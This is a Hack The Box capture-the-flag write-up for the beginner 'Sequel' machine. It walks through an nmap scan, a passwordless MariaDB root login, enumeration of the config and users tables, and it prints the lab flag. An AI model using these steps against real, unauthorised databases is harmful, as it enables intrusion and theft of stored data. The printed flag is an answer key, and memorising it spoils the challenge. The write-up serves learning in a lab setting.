# 🔐 Hack The Box – Sequel Write-up

**Platform:** Hack The Box  
**Machine:** Sequel  
**Difficulty:** Easy  
**Category:** Starting Point – Tier 1  
**Author:** Ajay M  
**Status:** Completed ✅

[View HTB Achievement](https://labs.hackthebox.com/achievement/machine/2309631/403)

---

## 🎯 Introduction

Sequel is an introductory Hack The Box machine that focuses on MySQL/MariaDB database enumeration.

The objective is to identify the exposed database service, connect to it, enumerate the available databases and tables, and retrieve the flag.

### Learning Objectives

- Network scanning using Nmap.
- MySQL/MariaDB service enumeration.
- Connecting to remote database services.
- Database and table enumeration.
- Executing basic SQL queries.
- Identifying security misconfigurations.

---

## 1. 🔎 Enumeration

First, perform an Nmap scan to identify open ports and running services.

**Command:**

```bash
nmap -sC -sV <TARGET_IP>
```

**Options:**
- `-sC` – Runs default Nmap scripts.
- `-sV` – Detects service versions.

**Result:**

```text
PORT     STATE SERVICE VERSION
3306/tcp open  mysql   MariaDB
```

**Observation:**

Port `3306` is open and running a MariaDB database service.

This indicates that the target exposes its database service over the network.

---

## 2. 🚀 Foothold – MySQL Connection

To interact with the remote database, install the MySQL client.

**Installation:**

```bash
sudo apt update
sudo apt install default-mysql-client
```

Attempt to connect to the target database using the root account.

**Command:**

```bash
mysql -h <TARGET_IP> -u root
```

**Options:**
- `-h` – Specifies the target IP address.
- `-u` – Specifies the database username.

The connection succeeds without requiring a password because the target allows passwordless root database authentication.

**SSL Troubleshooting:**

If you encounter an SSL/TLS error, use:

```bash
mysql --skip-ssl -h <TARGET_IP> -u root
```

---

## 3. 🗄️ Database Enumeration

After successfully connecting to MariaDB, enumerate the available databases.

### Step 1: Show Databases

```sql
SHOW DATABASES;
```

This command displays all accessible databases.

### Step 2: Select the HTB Database

```sql
USE htb;
```

The `htb` database is selected for further enumeration.

### Step 3: Show Tables

```sql
SHOW TABLES;
```

**Result:**

```text
+---------------+
| Tables_in_htb |
+---------------+
| config        |
| users         |
+---------------+
```

We identified two tables:

- `config`
- `users`

### Step 4: Enumerate the Config Table

```sql
SELECT * FROM config;
```

This query retrieves all records from the `config` table.

The output reveals the flag stored in the database.

### Step 5: Enumerate the Users Table

```sql
SELECT * FROM users;
```

This command retrieves all records from the `users` table.

It helps us understand the information stored in the database.

---

## 4. 🏁 Flag Retrieval

After successfully enumerating the `config` table, I retrieved the flag.

**Flag:**

```text
7b4bec00d1a39e3dd4e021ec3d915da8
```

<details>
<summary>Flag – Sequel</summary>

`7b4bec00d1a39e3dd4e021ec3d915da8`

</details>

**Result:** Successfully retrieved the flag and completed the machine.

---

## 5. 📚 Key Learnings

Through this machine, I learned:

- How to perform network scanning using Nmap.
- How to identify MySQL/MariaDB services.
- How to connect to remote database servers.
- How to troubleshoot MySQL SSL connection errors.
- How to enumerate databases and tables.
- How to execute basic SQL queries.
- Why exposed database services and weak authentication configurations are security risks.

---

## 6. 🛠️ Tools Used

| Tool | Purpose |
|---|---|
| Kali Linux | Penetration testing environment |
| Nmap | Network scanning |
| MySQL Client | Database connection |
| MariaDB | Database service |
| SQL | Database enumeration |

---

## 🏆 Achievement

**Machine:** Sequel  
**Platform:** Hack The Box  
**Status:** Completed ✅

[View My HTB Sequel Achievement](https://labs.hackthebox.com/achievement/machine/2309631/403)



<img width="1877" height="882" alt="image" src="https://github.com/user-attachments/assets/754720b3-12cc-40c0-a73f-4dc7d08c5aa9" />

<img width="1645" height="612" alt="image" src="https://github.com/user-attachments/assets/c042cf9a-ac00-49e7-b9e0-18bf40fe0d2c" />


<img width="1096" height="865" alt="image" src="https://github.com/user-attachments/assets/2f0879ed-555d-4a19-8251-509d5704ca47" />


---

*This write-up is part of my hands-on cybersecurity learning journey through Hack The Box. Created for educational purposes.*
